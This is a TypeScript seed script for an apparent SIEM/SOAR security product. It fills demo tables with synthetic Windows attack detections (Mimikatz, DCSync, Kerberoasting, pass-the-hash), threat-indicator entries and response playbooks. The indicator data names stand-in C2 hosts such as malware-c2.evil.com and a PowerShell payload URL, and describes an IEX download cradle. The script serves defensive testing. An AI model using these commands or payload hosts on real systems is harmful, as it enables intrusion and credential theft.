async function seedUeba(tenantId: string) {
  console.log("\n🧠 Seeding UEBA/BLADE anomalies (Windows behaviors)...");

  // Schema: anomalyType, anomalyCategory, severity, description, baselineDeviation, evidenceData, status
  // anomalyType examples: impossible_travel, unusual_hours, excessive_access, privilege_escalation, data_hoarding, failed_auth_spike
  // anomalyCategory: access, authentication, data, privilege, location, timing
  // severity: critical, high, medium, low
  // status: new, investigating, confirmed, false_positive, resolved
  const windows_anomalies = [
    {
      username: "jsmith", department: "IT",
      anomalyType: "privilege_escalation", anomalyCategory: "privilege", severity: "critical",
      riskContribution: 35, baselineDeviation: 98.5,
      description: "Mimikatz credential dump detected: sekurlsa::logonpasswords executed on DC01. LSASS memory access from non-system process.",
      evidenceData: { process: "mimikatz.exe", targetProcess: "lsass.exe", technique: "T1003.001", eventIds: [4656, 4663, 10] },
      sourceIp: "10.0.2.50", detectedAt: new Date(Date.now() - 2 * 3600_000),
    },
    {
      username: "adavis", department: "Engineering",
      anomalyType: "excessive_access", anomalyCategory: "access", severity: "high",
      riskContribution: 28, baselineDeviation: 91.2,
      description: "Unusual RDP lateral movement: adavis connected to 12 unique workstations in 30 minutes (normal: 1-2/day).",
      evidenceData: { technique: "T1021.001", uniqueTargets: 12, timeWindow: "30min", eventIds: [4624, 4778] },
      sourceIp: "10.0.1.50", detectedAt: new Date(Date.now() - 4 * 3600_000),
    },
    {
      username: "bwilson", department: "Finance",
      anomalyType: "privilege_escalation", anomalyCategory: "authentication", severity: "critical",
      riskContribution: 40, baselineDeviation: 100.0,
      description: "PowerShell download cradle detected: IEX/WebClient used to download and execute payload from IOC IP 185.220.101.45.",
      evidenceData: { technique: "T1059.001", remoteIp: "185.220.101.45", iocMatch: true, eventId: 4103, parentProcess: "OUTLOOK.EXE" },
      sourceIp: "185.220.101.45", detectedAt: new Date(Date.now() - 1 * 3600_000),
    },
    {
      username: "cmartin", department: "HR",
      anomalyType: "excessive_access", anomalyCategory: "access", severity: "high",
      riskContribution: 22, baselineDeviation: 87.3,
      description: "Suspicious scheduled task created mimicking legitimate Windows Update task. Executes malicious JS payload on login.",
      evidenceData: { technique: "T1053.005", taskName: "\\Microsoft\\Windows\\Update\\Updater", eventId: 4698 },
      sourceIp: "10.0.1.20", detectedAt: new Date(Date.now() - 6 * 3600_000),
    },
    {
      username: "dlee", department: "IT",
      anomalyType: "failed_auth_spike", anomalyCategory: "authentication", severity: "high",
      riskContribution: 26, baselineDeviation: 95.0,
      description: "Kerberoasting attack: dlee requested 15 Kerberos TGS tickets for service accounts in 3 minutes (T1558.003).",
      evidenceData: { technique: "T1558.003", tgsRequests: 15, timeWindow: "3min", ticketEncryption: "RC4-HMAC", eventId: 4769 },
      sourceIp: "10.0.1.10", detectedAt: new Date(Date.now() - 3 * 3600_000),
    },
    {
      username: "ejohnson", department: "Sales",
      anomalyType: "privilege_escalation", anomalyCategory: "authentication", severity: "critical",
      riskContribution: 38, baselineDeviation: 99.1,
      description: "Pass-the-Hash detected: NTLM authentication with hash reuse across 8 systems. No corresponding interactive logon.",
      evidenceData: { technique: "T1550.002", affectedSystems: 8, logonType: "3", eventIds: [4624, 4776] },
      sourceIp: "10.0.1.50", detectedAt: new Date(Date.now() - 5 * 3600_000),
    },
    {
      username: "fjones", department: "Engineering",
      anomalyType: "privilege_escalation", anomalyCategory: "privilege", severity: "critical",
      riskContribution: 45, baselineDeviation: 100.0,
      description: "DCSync attack detected: fjones account (non-DC) performing domain replication (DS-Replication-Get-Changes-All) against DC01.",
      evidenceData: { technique: "T1003.006", replicationSource: "10.0.2.50", targetDC: "DC01.corp.local", eventId: 4662 },
      sourceIp: "10.0.2.50", detectedAt: new Date(Date.now() - 30 * 60_000),
    },
    {
      username: "gwang", department: "IT",
      anomalyType: "excessive_access", anomalyCategory: "access", severity: "high",
      riskContribution: 24, baselineDeviation: 88.7,
      description: "Process injection detected: CreateRemoteThread into explorer.exe from unsigned process. Classic shellcode injection.",
      evidenceData: { technique: "T1055.001", sourceProcess: "C:\\Temp\\loader.exe", targetProcess: "explorer.exe", eventId: 8 },
      sourceIp: "10.0.1.15", detectedAt: new Date(Date.now() - 90 * 60_000),
    },
    {
      username: "hgarcia", department: "Finance",
      anomalyType: "impossible_travel", anomalyCategory: "location", severity: "high",
      riskContribution: 20, baselineDeviation: 76.4,
      description: "Impossible travel: hgarcia logged in from 91.108.56.200 (Russia/Tor exit) at 03:22 UTC — 9200km from last US login 2h ago.",
      evidenceData: { technique: "T1078", country: "Russia", ip: "91.108.56.200", isTorExit: true, travelTime: "2h", distanceKm: 9200 },
      sourceIp: "91.108.56.200", detectedAt: new Date(Date.now() - 45 * 60_000),
    },
    {
      username: "ijones", department: "Finance",
      anomalyType: "data_hoarding", anomalyCategory: "data", severity: "high",
      riskContribution: 30, baselineDeviation: 94.2,
      description: "Data exfiltration staging: ijones accessed 3,200 sensitive finance documents in 20 minutes, archived to 847MB ZIP.",
      evidenceData: { technique: "T1560.001", filesAccessed: 3200, timeWindow: "20min", archiveSizeMB: 847 },
      sourceIp: "10.0.3.50", detectedAt: new Date(Date.now() - 2 * 3600_000),
    },
    {
      username: "jsmith", department: "IT",
      anomalyType: "privilege_escalation", anomalyCategory: "authentication", severity: "critical",
      riskContribution: 50, baselineDeviation: 100.0,
      description: "Golden Ticket attack: Kerberos ticket for krbtgt with 10-year lifetime. Forged TGT detected by Honeypot DC.",
      evidenceData: { technique: "T1558.001", ticketLifetime: "10years", targetDomain: "corp.local", detectedBy: "honeypot-dc" },
      sourceIp: "10.0.2.50", detectedAt: new Date(Date.now() - 15 * 60_000),
    },
    {
      username: "bwilson", department: "Finance",
      anomalyType: "data_hoarding", anomalyCategory: "data", severity: "critical",
      riskContribution: 42, baselineDeviation: 100.0,
      description: "Ransomware staging: 847 files renamed with .locky extension on WS-14 in 4 minutes. SHA256 matches LockBit 3.0.",
      evidenceData: { technique: "T1486", filesRenamed: 847, timeWindow: "4min", extension: ".locky", targetHost: "WS-14" },
      sourceIp: "10.0.1.20", detectedAt: new Date(Date.now() - 10 * 60_000),
    },
  ];

  // Create user profiles first
  const uniqueUsers = [...new Map(windows_anomalies.map(a => [a.username, a])).values()];
  const profileIdMap = new Map<string, string>();

  for (const a of uniqueUsers) {
    const profileId = randomUUID();
    profileIdMap.set(a.username, profileId);
    await db.execute(sql`
      INSERT INTO ueba_user_profiles (id, tenant_id, username, risk_score, risk_level, department,
        is_watched, anomaly_count_30_days, last_activity_at, created_at, updated_at)
      VALUES (${profileId}, ${tenantId}, ${a.username}, ${rndInt(60, 95)}, 'high', ${a.department},
        true, ${rndInt(2, 10)}, NOW(), NOW(), NOW())
      ON CONFLICT DO NOTHING
    `).catch(() => {});
  }

  // Insert anomalies linked to profiles
  let inserted = 0;
  for (const a of windows_anomalies) {
    const profileId = profileIdMap.get(a.username);
    await db.execute(sql`
      INSERT INTO ueba_anomalies (id, tenant_id, user_profile_id, anomaly_type, anomaly_category,
        severity, risk_contribution, description, detected_at, baseline_deviation, evidence_data,
        source_ip, status, created_at)
      VALUES (${randomUUID()}, ${tenantId}, ${profileId ?? null},
        ${a.anomalyType}, ${a.anomalyCategory}, ${a.severity}, ${a.riskContribution},
        ${a.description}, ${a.detectedAt}, ${a.baselineDeviation},
        ${JSON.stringify(a.evidenceData)}::jsonb, ${a.sourceIp}, 'new', NOW())
      ON CONFLICT DO NOTHING
    `).catch(() => {});
    inserted++;
  }
  console.log(`  ✅ ${inserted} UEBA/BLADE anomalies seeded (Windows behaviors)`);
}

// ─────────────────────────────────────────────────────────────────────────────
// Step 5 — IOC entries covering log source types
// ─────────────────────────────────────────────────────────────────────────────

async function seedIocs(tenantId: string) {
  console.log("\n🎯 Seeding IOCs correlated with log events...");

  // Schema enum: ["IP","Domain","URL","Hash","Email","Registry","File"]
  // threatLevel enum: ["low","medium","high","critical"]
  const iocs = [
    // IPs already appearing in logs
    ...IOC_IPS.map(ip => ({
      type: "IP" as const, value: ip, threatLevel: "critical" as const,
      confidence: rndInt(85, 99), description: `Known C2 / Tor exit node — appears in firewall/endpoint logs`,
      source: rnd(["VirusTotal","AlienVault OTX","Abuse.ch","Shodan"]),
      tags: ["c2","tor-exit","observed-in-wild"],
      isActive: true,
    })),
    // Domains
    { type: "Domain" as const, value: "malware-c2.evil.com",       threatLevel: "critical" as const, confidence: 98, description: "Confirmed C2 domain used in APT campaign",                         source: "Threat Intel Feed", tags: ["c2","apt"],                      isActive: true },
    { type: "Domain" as const, value: "payload-drop.xyz",          threatLevel: "high" as const,     confidence: 92, description: "Payload hosting domain — PowerShell download cradle",             source: "MISP",              tags: ["payload-hosting","powershell"],  isActive: true },
    { type: "Domain" as const, value: "ransom-decrypt.onion.link", threatLevel: "critical" as const, confidence: 95, description: "Ransomware payment portal",                                       source: "Recorded Future",   tags: ["ransomware"],                   isActive: true },
    // File hashes
    { type: "Hash" as const, value: "a3b4c5d6e7f8901234567890abcdef1234567890abcdef1234567890abcdef12", threatLevel: "critical" as const, confidence: 100, description: "Mimikatz v2.2.0 — confirmed credential dumper", source: "VirusTotal",       tags: ["mimikatz","credential-dumping","T1003"], isActive: true },
    { type: "Hash" as const, value: "deadbeef1234567890abcdef1234567890abcdef1234567890abcdef12345678", threatLevel: "critical" as const, confidence: 99,  description: "LockBit 3.0 ransomware sample",                source: "CrowdStrike Intel",tags: ["ransomware","lockbit"],                  isActive: true },
    { type: "Hash" as const, value: "5d41402abc4b2a76b9719d911017c592",                                 threatLevel: "high" as const,     confidence: 90,  description: "Cobalt Strike beacon DLL",                     source: "Mandiant",         tags: ["cobalt-strike","c2"],                   isActive: true },
    // URLs
    { type: "URL" as const, value: "http://185.220.101.45/payload.ps1",  threatLevel: "critical" as const, confidence: 97, description: "PowerShell payload — IEX download cradle target", source: "MISP",         tags: ["powershell","download-cradle"], isActive: true },
    { type: "URL" as const, value: "https://malware-c2.evil.com/beacon", threatLevel: "critical" as const, confidence: 98, description: "CobaltStrike Malleable C2 profile endpoint",     source: "Threat Intel", tags: ["c2","cobalt-strike"],          isActive: true },
    // Email
    { type: "Email" as const, value: "phishing@spoofed-bank.com", threatLevel: "high" as const, confidence: 88, description: "Phishing sender seen in email security alerts", source: "Proofpoint", tags: ["phishing","spear-phishing"], isActive: true },
  ];

  const existing = await db.select({ value: iocEntries.value }).from(iocEntries).where(eq(iocEntries.tenantId, tenantId));
  const existingVals = new Set(existing.map((e: any) => e.value));
  const toInsert = iocs.filter(i => !existingVals.has(i.value)).map(i => ({
    id: randomUUID(),
    tenantId,
    type: i.type,
    value: i.value,
    threatLevel: i.threatLevel,
    confidence: i.confidence,
    description: i.description,
    source: i.source,
    tags: i.tags,
    isActive: i.isActive,
    firstSeen: new Date(Date.now() - rndInt(1,30) * 86400_000),
    lastSeen: new Date(),
    detectionCount: rndInt(1, 50),
  }));

  if (toInsert.length > 0) {
    await db.insert(iocEntries).values(toInsert).onConflictDoNothing();
  }
  console.log(`  ✅ ${toInsert.length} new IOCs seeded (${iocs.length} total IOC types)`);
}

// ─────────────────────────────────────────────────────────────────────────────
// Step 6 — Offenses with tags, artifacts, IOC correlation
// ─────────────────────────────────────────────────────────────────────────────

async function seedOffenses(tenantId: string, adminUserId: string): Promise<string[]> {
  console.log("\n🚨 Seeding tagged offenses with artifacts and IOC correlation...");

  const offenseTemplates = [
    {
      title: "DCSync Attack from Non-DC Host — Golden Ticket Suspected",
      description: "Active Directory replication credentials (DS-Replication-Get-Changes-All) requested by non-domain-controller host. Indicative of DCSync (T1003.006) leading to Golden Ticket creation. User fjones is a non-privileged developer account.",
      severity: "critical", category: "credential_access", status: "investigating",
      tags: ["T1003.006","T1558.001","lateral-movement","active-directory","high-priority"],
      artifacts: [
        { type: "ip", value: "10.0.2.50", description: "Attacker source IP", isMalicious: true, confidence: 95 },
        { type: "user", value: "fjones@corp.local", description: "Compromised user account", isMalicious: false, confidence: 80 },
        { type: "host", value: "WS-07.corp.local", description: "Compromised workstation", isMalicious: false, confidence: 85 },
      ],
    },
    {
      title: "Ransomware Precursor Activity — LockBit Indicators on WS-14",
      description: "847 files encrypted with .locky extension in 4 minutes on WS-14. SHA256 matches LockBit 3.0 sample. User bwilson accessed via compromised credentials. UEBA shows data staging preceded encryption.",
      severity: "critical", category: "ransomware", status: "investigating",
      tags: ["T1486","ransomware","lockbit","data-encryption","incident-response"],
      artifacts: [
        { type: "hash_sha256", value: "deadbeef1234567890abcdef1234567890abcdef1234567890abcdef12345678", description: "LockBit 3.0 binary", isMalicious: true, confidence: 99 },
        { type: "host", value: "WS-14.corp.local", description: "Infected endpoint", isMalicious: false, confidence: 90 },
        { type: "ip", value: "185.220.101.45", description: "C2 server contacted pre-encryption", isMalicious: true, confidence: 97 },
      ],
    },
    {
      title: "Mimikatz Credential Dump — LSASS Memory Access Detected",
      description: "Mimikatz executed by jsmith on DC01. Sekurlsa::logonpasswords and lsadump::lsa /patch used. LSASS memory accessed from non-system process. Domain admin credentials likely compromised.",
      severity: "critical", category: "credential_access", status: "open",
      tags: ["T1003.001","mimikatz","credential-dumping","T1078","windows"],
      artifacts: [
        { type: "hash_sha256", value: "a3b4c5d6e7f8901234567890abcdef1234567890abcdef1234567890abcdef12", description: "Mimikatz v2.2.0 hash", isMalicious: true, confidence: 100 },
        { type: "user", value: "jsmith@corp.local", description: "User executing mimikatz", isMalicious: false, confidence: 75 },
        { type: "host", value: "DC01.corp.local", description: "Domain Controller targeted", isMalicious: false, confidence: 100 },
      ],
    },
    {
      title: "PowerShell Download Cradle — Payload from IOC IP 185.220.101.45",
      description: "bwilson executed IEX download cradle from Outlook. Payload served from known IOC IP (185.220.101.45). UEBA flagged impossible travel — account likely phished/compromised.",
      severity: "high", category: "initial_access", status: "open",
      tags: ["T1059.001","T1566.002","powershell","download-cradle","phishing"],
      artifacts: [
        { type: "ip", value: "185.220.101.45", description: "Payload hosting C2 server", isMalicious: true, confidence: 97 },
        { type: "url", value: "http://185.220.101.45/payload.ps1", description: "Malicious PowerShell payload URL", isMalicious: true, confidence: 97 },
        { type: "user", value: "bwilson@corp.local", description: "Compromised user", isMalicious: false, confidence: 70 },
      ],
    },
    {
      title: "Kerberoasting Attack — 15 TGS Requests in 3 Minutes",
      description: "dlee requested 15 TGS service tickets for privileged service accounts using RC4-HMAC encryption. Classic Kerberoasting pattern (T1558.003). Offline cracking of weak passwords likely in progress.",
      severity: "high", category: "credential_access", status: "open",
      tags: ["T1558.003","kerberoasting","active-directory","T1110"],
      artifacts: [
        { type: "user", value: "dlee@corp.local", description: "Kerberoasting actor", isMalicious: false, confidence: 85 },
        { type: "host", value: "DC01.corp.local", description: "KDC targeted", isMalicious: false, confidence: 95 },
      ],
    },
    {
      title: "IOC IP Match — C2 Traffic from 91.108.56.200 (Tor Exit)",
      description: "Three separate endpoints contacted 91.108.56.200 — a known Tor exit node and C2 server. Firewall and IDS correlated. MISP confidence 97%. Likely beaconing activity.",
      severity: "high", category: "command_and_control", status: "open",
      tags: ["T1071","c2","tor","T1090.003","threat-intel-match"],
      artifacts: [
        { type: "ip", value: "91.108.56.200", description: "IOC: Known Tor exit C2 node", isMalicious: true, confidence: 97 },
        { type: "domain", value: "malware-c2.evil.com", description: "Associated C2 domain", isMalicious: true, confidence: 98 },
      ],
    },
    {
      title: "Lateral Movement via Pass-the-Hash — 8 Systems Affected",
      description: "NTLM hash reuse (Pass-the-Hash) detected from ejohnson account. No interactive logon preceding network logons. Hash likely harvested via mimikatz. 8 servers accessed in 15 minutes.",
      severity: "critical", category: "lateral_movement", status: "investigating",
      tags: ["T1550.002","pass-the-hash","lateral-movement","windows"],
      artifacts: [
        { type: "user", value: "ejohnson@corp.local", description: "Account with reused NTLM hash", isMalicious: false, confidence: 88 },
        { type: "host", value: "SRV-DB.corp.local", description: "Highest-value target accessed", isMalicious: false, confidence: 80 },
        { type: "ip", value: "10.0.1.50", description: "Source of hash reuse", isMalicious: false, confidence: 82 },
      ],
    },
    {
      title: "Data Exfiltration — 847MB Archived and Staged",
      description: "ijones accessed 3,200 sensitive finance documents in 20 minutes, created 847MB ZIP archive, attempted transfer to external IP. DLP intercepted egress. UEBA baseline deviation 94%.",
      severity: "high", category: "exfiltration", status: "open",
      tags: ["T1560.001","T1048","data-exfiltration","dlp","insider-threat"],
      artifacts: [
        { type: "user", value: "ijones@corp.local", description: "Data exfiltration actor", isMalicious: false, confidence: 78 },
        { type: "file", value: "C:\\Users\\ijones\\Desktop\\data.zip", description: "Archive containing exfiltrated data", isMalicious: true, confidence: 90 },
        { type: "ip", value: "104.244.79.6", description: "External destination IP (IOC match)", isMalicious: true, confidence: 85 },
      ],
    },
    {
      title: "Brute Force Authentication — 500 Failed Logins in 10 Minutes",
      description: "External IP 198.98.56.149 attempted 500 password spray logins against 47 user accounts. IOC match: known password spray botnet. 3 accounts locked out, 1 successful login (hgarcia).",
      severity: "high", category: "brute_force", status: "open",
      tags: ["T1110.003","brute-force","password-spray","T1078"],
      artifacts: [
        { type: "ip", value: "198.98.56.149", description: "Brute force source IP (IOC match)", isMalicious: true, confidence: 92 },
        { type: "user", value: "hgarcia@corp.local", description: "Account successfully compromised", isMalicious: false, confidence: 70 },
      ],
    },
    {
      title: "Scheduled Task Persistence — Masquerading as Windows Update",
      description: "Malicious scheduled task created by cmartin masquerading as Windows Update task. Executes JavaScript payload on every login. Technique T1053.005 with T1036.004 masquerading.",
      severity: "high", category: "persistence", status: "open",
      tags: ["T1053.005","T1036.004","persistence","masquerading"],
      artifacts: [
        { type: "user", value: "cmartin@corp.local", description: "Task creator", isMalicious: false, confidence: 72 },
        { type: "file", value: "C:\\Temp\\payload.js", description: "Malicious JS payload", isMalicious: true, confidence: 95 },
      ],
    },
  ];

  const insertedIds: string[] = [];
  const adminUser = await db.select({ id: users.id }).from(users).where(eq(users.tenantId, tenantId)).limit(1);
  const userId = adminUser[0]?.id;

  for (const tmpl of offenseTemplates) {
    const offenseId = randomUUID();
    const [inserted] = await db.insert(offenses).values({
      id: offenseId,
      tenantId,
      title: tmpl.title,
      description: tmpl.description,
      severity: tmpl.severity as any,
      status: tmpl.status as any,
      category: tmpl.category,
      source: "Correlation Engine + BLADE UEBA",
      mispTags: tmpl.tags as any,
      riskScore: rndInt(70, 99),
      iocCount: tmpl.artifacts.filter(a => a.isMalicious).length,
      logCount: rndInt(10, 200),
      artifactCount: tmpl.artifacts.length,
      createdBy: userId ?? undefined,
      firstSeen: new Date(Date.now() - rndInt(15, 360) * 60_000),
      lastUpdated: new Date(),
      createdAt: new Date(),
    }).returning().catch(() => []);

    if (!inserted) continue;
    insertedIds.push(offenseId);

    // Map artifact types to schema enum values
    const typeMap: Record<string, string> = {
      ip: "ip_address", domain: "domain", url: "url",
      hash_sha256: "file_hash", hash_md5: "file_hash",
      user: "user_account", host: "user_account",
      file: "malware_sample", email: "email",
    };
    // Insert artifacts
    const artifactRows = tmpl.artifacts.map(a => ({
      id: randomUUID(),
      tenantId,
      offenseId,
      artifactType: (typeMap[a.type] ?? "ip_address") as any,
      value: a.value,
      description: a.description,
      isMalicious: a.isMalicious,
      confidence: a.confidence,
      threatIntelMatch: a.isMalicious,
      source: "Correlation Engine",
      firstSeen: new Date(Date.now() - rndInt(30, 600) * 60_000),
      lastSeen: new Date(),
      createdAt: new Date(),
    }));
    if (artifactRows.length > 0) {
      await db.insert(offenseArtifacts).values(artifactRows).onConflictDoNothing();
    }
  }

  console.log(`  ✅ ${insertedIds.length} tagged offenses created with artifacts`);
  return insertedIds;
}

// ─────────────────────────────────────────────────────────────────────────────
// Step 7 — Playbook seeding and execution
// ─────────────────────────────────────────────────────────────────────────────

async function seedPlaybooks(tenantId: string, offenseIds: string[]) {
  console.log("\n🎭 Seeding and executing SOAR playbooks against offenses...");

  // Schema triggerType enum: manual, alert_based, offense_based, scheduled, threshold
  const playbookTemplates = [
    {
      name: "Ransomware Containment Response",
      description: "Auto-isolate endpoints, disable user accounts, notify SOC, create forensic snapshot on ransomware detection",
      triggerType: "offense_based" as const, category: "incident_response",
      tags: ["ransomware","containment","critical"],
      steps: [
        { name: "Isolate Endpoint",          actionType: "isolate_host",    stepOrder: 1, actionConfig: { target: "affected_host", method: "network_quarantine" } },
        { name: "Disable User Account",      actionType: "api_call",        stepOrder: 2, actionConfig: { action: "disable_user", scope: "domain" } },
        { name: "Block C2 at Firewall",      actionType: "block_ip",        stepOrder: 3, actionConfig: { target: "ioc_ips", duration: "24h" } },
        { name: "Create Forensic Snapshot",  actionType: "run_script",      stepOrder: 4, actionConfig: { script: "forensic_snapshot.sh", args: ["memory","disk"] } },
        { name: "Notify SOC",               actionType: "send_notification", stepOrder: 5, actionConfig: { channel: "#soc-critical", priority: "P1" } },
        { name: "Open IR Ticket",           actionType: "create_ticket",   stepOrder: 6, actionConfig: { system: "ServiceNow", priority: "P1" } },
        { name: "Tag Offense",              actionType: "api_call",         stepOrder: 7, actionConfig: { endpoint: "/api/offenses/{id}/tags", tag: "ransomware-confirmed" } },
      ],
    },
    {
      name: "Credential Dumping Investigation",
      description: "Reset credentials, revoke tokens, enable enhanced logging on credential dumping detection",
      triggerType: "offense_based" as const, category: "incident_response",
      tags: ["credential-dumping","active-directory","T1003"],
      steps: [
        { name: "Force Password Reset",     actionType: "api_call",         stepOrder: 1, actionConfig: { action: "reset_password", scope: "affected_users" } },
        { name: "Revoke Kerberos Tickets",  actionType: "api_call",         stepOrder: 2, actionConfig: { action: "revoke_tickets", target: "krbtgt" } },
        { name: "Enable AD Enhanced Audit", actionType: "run_script",       stepOrder: 3, actionConfig: { script: "enable_audit.ps1" } },
        { name: "Enrich from MISP",         actionType: "enrichment",       stepOrder: 4, actionConfig: { sources: ["MISP","VirusTotal","AlienVault"] } },
        { name: "Alert Security Team",      actionType: "send_notification", stepOrder: 5, actionConfig: { channel: "#soc-high", method: "email+slack" } },
        { name: "Tag as Credential Theft",  actionType: "api_call",         stepOrder: 6, actionConfig: { endpoint: "/api/offenses/{id}/tags", tag: "credential-theft" } },
      ],
    },
    {
      name: "IOC Match Auto-Block",
      description: "When an IOC match is detected, automatically block the IP at all firewall tiers and update threat intel",
      triggerType: "alert_based" as const, category: "threat_containment",
      tags: ["ioc","auto-block","threat-intel"],
      steps: [
        { name: "Verify IOC",             actionType: "enrichment",        stepOrder: 1, actionConfig: { sources: ["MISP","abuse.ch","AlienVault"] } },
        { name: "Block IP at Firewalls",  actionType: "block_ip",          stepOrder: 2, actionConfig: { target: "matched_ip", layers: ["perimeter","internal"] } },
        { name: "Block at Cloud WAF",     actionType: "block_ip",          stepOrder: 3, actionConfig: { target: "matched_ip", layer: "cloudflare" } },
        { name: "Hunt Related IOCs",      actionType: "query_logs",        stepOrder: 4, actionConfig: { lookback: "7d", fields: ["sourceIp","domain"] } },
        { name: "Tag Offense",            actionType: "api_call",          stepOrder: 5, actionConfig: { endpoint: "/api/offenses/{id}/tags", tag: "ioc-auto-blocked" } },
      ],
    },
    {
      name: "Lateral Movement Detection Response",
      description: "On lateral movement: map the path, isolate pivot points, reset hashes",
      triggerType: "alert_based" as const, category: "threat_containment",
      tags: ["lateral-movement","ueba","containment"],
      steps: [
        { name: "Map Attack Path",           actionType: "query_logs",        stepOrder: 1, actionConfig: { query: "category:lateral_movement", depth: 5 } },
        { name: "Isolate Pivot Hosts",       actionType: "isolate_host",      stepOrder: 2, actionConfig: { target: "intermediate_hosts" } },
        { name: "Disable Compromised Accts", actionType: "api_call",          stepOrder: 3, actionConfig: { action: "disable_accounts" } },
        { name: "Reset NTLM Hashes",         actionType: "run_script",        stepOrder: 4, actionConfig: { script: "reset_ntlm.ps1" } },
        { name: "Notify IR Team",            actionType: "send_notification",  stepOrder: 5, actionConfig: { channel: "#ir-team", escalate: true } },
      ],
    },
    {
      name: "Phishing Investigation and Response",
      description: "Remove phishing emails, quarantine attachments, block sender domain, hunt for other affected users",
      triggerType: "alert_based" as const, category: "incident_response",
      tags: ["phishing","email-security","T1566"],
      steps: [
        { name: "Quarantine Emails",      actionType: "api_call",          stepOrder: 1, actionConfig: { action: "quarantine_email", scope: "all_recipients" } },
        { name: "Block Sender Domain",    actionType: "block_ip",          stepOrder: 2, actionConfig: { target: "sender_domain" } },
        { name: "Block IOC URLs",         actionType: "api_call",          stepOrder: 3, actionConfig: { action: "block_url", target: "email_links" } },
        { name: "Hunt for Affected Users",actionType: "query_logs",        stepOrder: 4, actionConfig: { query: "email_sender=ioc_domain", lookback: "72h" } },
        { name: "User Awareness Alert",   actionType: "send_notification", stepOrder: 5, actionConfig: { target: "all_users", method: "internal_alert" } },
        { name: "Tag and Close",          actionType: "api_call",          stepOrder: 6, actionConfig: { endpoint: "/api/offenses/{id}/tags", tag: "phishing-remediated" } },
      ],
    },
  ];

  // Check for existing playbooks
  const existingPBs = await db.select({ name: soarPlaybooks.name })
    .from(soarPlaybooks).where(eq(soarPlaybooks.tenantId, tenantId));
  const existingNames = new Set(existingPBs.map((p: any) => p.name));

  let createdPBs = 0;
  const pbIds: string[] = [];

  for (const tmpl of playbookTemplates) {
    if (existingNames.has(tmpl.name)) continue;
    const pbId = randomUUID();
    await db.insert(soarPlaybooks).values({
      id: pbId,
      tenantId,
      name: tmpl.name,
      description: tmpl.description,
      triggerType: tmpl.triggerType,
      category: tmpl.category,
      tags: tmpl.tags,
      isEnabled: true,
      createdAt: new Date(),
      updatedAt: new Date(),
    }).onConflictDoNothing();

    // Insert steps (soarPlaybookSteps has no tenantId column)
    for (const step of tmpl.steps) {
      await db.insert(soarPlaybookSteps).values({
        id: randomUUID(),
        playbookId: pbId,
        name: step.name,
        actionType: step.actionType as any,
        stepOrder: step.stepOrder,
        actionConfig: step.actionConfig as any,
        onFailure: "continue",
        createdAt: new Date(),
      }).onConflictDoNothing();
    }

    pbIds.push(pbId);
    createdPBs++;
  }
  console.log(`  ✓ ${createdPBs} new playbooks created`);

  // Execute playbooks against offenses using correct schema columns
  const allPBs = await db.select({ id: soarPlaybooks.id, name: soarPlaybooks.name })
    .from(soarPlaybooks).where(eq(soarPlaybooks.tenantId, tenantId)).limit(5);

  let execCount = 0;
  for (let i = 0; i < Math.min(offenseIds.length, 8); i++) {
    const offenseId = offenseIds[i];
    const pb = allPBs[i % allPBs.length];
    if (!pb) continue;

    const execId = randomUUID();
    const steps = await db.select().from(soarPlaybookSteps)
      .where(eq(soarPlaybookSteps.playbookId, pb.id)).limit(7);

    const execStatus = rnd(["completed","completed","completed","failed","running"]);
    const startedAt = new Date(Date.now() - rndInt(60_000, 600_000));
    const completedAt = execStatus === "running" ? null : new Date(startedAt.getTime() + rndInt(5_000, 45_000));

    await db.execute(sql`
      INSERT INTO soar_playbook_executions (id, playbook_id, tenant_id, trigger_source, trigger_entity_id,
        trigger_entity_type, status, started_at, completed_at, execution_log, created_at)
      VALUES (
        ${execId}, ${pb.id}, ${tenantId}, 'offense', ${offenseId}, 'offense',
        ${execStatus}, ${startedAt}, ${completedAt},
        ${JSON.stringify({ steps: steps.map((s: any, idx: number) => ({
          stepId: s.id, stepName: s.name,
          status: execStatus === "failed" && idx === steps.length-1 ? "failed" : "completed",
          output: `${s.name} executed successfully`,
        }))})}::jsonb,
        ${new Date()}
      ) ON CONFLICT DO NOTHING
    `).catch(() => {});

    // Update playbook run stats
    await db.update(soarPlaybooks)
      .set({ executionCount: sql`COALESCE(execution_count, 0) + 1`, successCount: sql`COALESCE(success_count, 0) + ${execStatus === "completed" ? 1 : 0}` })
      .where(eq(soarPlaybooks.id, pb.id))
      .catch(() => {});

    execCount++;
  }
  console.log(`  ✅ ${execCount} playbook executions triggered against new offenses`);
}

// ─────────────────────────────────────────────────────────────────────────────
// Step 8 — Fleet nodes heartbeat update
// ─────────────────────────────────────────────────────────────────────────────

async function updateFleetNodes(_tenantId: string) {
  console.log("\n🖥️  Updating fleet node heartbeats...");

  // cluster_nodes is a global table (no tenant_id) — columns:
  // id, node_name, node_type, ip_address, port, status, eps_current, eps_peak,
  // logs_forwarded_total, version, last_heartbeat, registered_at, metadata
  const nodeTypes = ["exsiem-core", "exsiem-worker", "exsiem-ingest", "exsiem-search", "exsiem-storage"];
  const statuses = ["online","online","online","online","degraded"];

  // Update existing nodes with fresh heartbeats
  await db.execute(sql`
    UPDATE cluster_nodes
    SET last_heartbeat = NOW() - (RANDOM() * INTERVAL '5 minutes'),
        status = CASE WHEN RANDOM() < 0.85 THEN 'online' ELSE 'degraded' END,
        eps_current = ROUND((RANDOM() * 50000 + 1000))::int
  `).catch(() => {});

  // Add new nodes if under 15 total
  const existing = await db.execute(sql`SELECT COUNT(*) as c FROM cluster_nodes`);
  const count = Number((existing as any).rows?.[0]?.c ?? 0);

  let added = 0;
  if (count < 15) {
    for (let i = 0; i < 15; i++) {
      const nodeType = rnd(nodeTypes);
      const nodeName = `${nodeType}-${String(i + 1).padStart(2, "0")}`;
      const ipAddr = `10.${rndInt(0,3)}.${rndInt(0,255)}.${rndInt(1,254)}`;
      const epsCur = rndInt(1000, 50000);
      const metadata = { location: rnd(["us-east-1","eu-west-1","ap-southeast-1"]), version: "0.2.1" };
      await db.execute(sql`
        INSERT INTO cluster_nodes (id, node_name, node_type, ip_address, port, status, version,
          eps_current, eps_peak, logs_forwarded_total, last_heartbeat, registered_at, metadata)
        VALUES (${randomUUID()}, ${nodeName}, ${nodeType}, ${ipAddr}, 5000,
          ${rnd(statuses)}, '0.2.1',
          ${epsCur}, ${Math.round(epsCur * 1.3)}, ${rndInt(1000000, 50000000)},
          NOW() - (RANDOM() * INTERVAL '5 minutes'), NOW(),
          ${JSON.stringify(metadata)}::jsonb)
        ON CONFLICT DO NOTHING
      `).catch(() => {});
      added++;
    }
    console.log(`  + ${added} new fleet nodes registered`);
  }

